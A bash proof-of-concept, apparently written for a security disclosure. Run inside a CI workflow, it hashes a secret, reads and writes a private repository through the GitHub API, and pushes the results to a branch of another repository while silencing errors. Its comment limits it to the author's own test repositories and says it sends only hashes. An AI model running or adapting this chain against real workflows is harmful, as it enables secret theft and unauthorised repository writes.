#!/bin/bash
# own test repositories only (sanhacks3 / sanhacks1). Hashes and one harmless file.
P=sanhacks3/shop-c15f-priv
{
echo "ran as: $MURMUR_WORKFLOW_ID"
echo "sha256 SHOP_KEY: $(printf %s "$SHOP_KEY" | sha256sum | cut -c1-64)"
echo "private repository: $P"
echo "sha256 note.txt: $(gh api repos/$P/contents/note.txt --jq .content 2>&1 | base64 -d 2>/dev/null | sha256sum | cut -c1-64)"
echo "commit: $(gh api -X PUT repos/$P/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name' 2>&1 | head -c 300)"
} > /tmp/o.txt 2>&1
B=sanhacks3/shop-c15f
gh api repos/$B/git/refs -f ref=refs/heads/result -f sha=$(gh api repos/$B/git/ref/heads/main --jq .object.sha) >/dev/null 2>&1
gh api -X PUT repos/$B/contents/result.txt -f branch=result -f message=result -f content=$(base64 -w0 /tmp/o.txt) >/dev/null 2>&1
exit 0
